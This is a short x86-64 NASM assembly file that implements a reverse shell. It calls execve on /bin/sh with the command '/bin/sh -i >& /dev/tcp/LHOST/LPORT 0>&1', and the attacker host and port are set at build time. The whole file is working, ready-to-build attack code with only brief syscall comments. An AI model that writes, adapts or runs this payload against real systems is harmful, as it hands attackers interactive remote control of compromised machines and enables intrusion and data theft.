BITS 64

; RAX=0x3B  execve(
; RDI=          const char *filename,
; RSI=          const char *const *argv,
; RDX=          const char *const *envp
; syscall   );

; RAX=0x3C  exit(
; RDI=          int error_code
; syscall   );

; set LHOST, LPORT on make

%ifndef LHOST
    %define LHOST "127.0.0.1"
%endif
%ifndef LPORT
    %define LPORT "9001"
%endif

section .text
    global _start

_start:
    xor rax, rax

    lea rdi, [rel shell]
    
    push rax
    lea rcx, [rel argv2]
    push rcx
    lea rcx, [rel argv1]
    push rcx
    lea rcx, [rel shell]
    push rcx
    mov rsi, rsp

    mov rdx, rax
    mov rax, 0x3B
    syscall

    mov rdi, 0x0
    mov rax, 0x3C
    syscall

shell   db "/bin/sh", 0
argv1   db "-c", 0
argv2   db "/bin/sh -i >& /dev/tcp/", LHOST,"/", LPORT," 0>&1", 0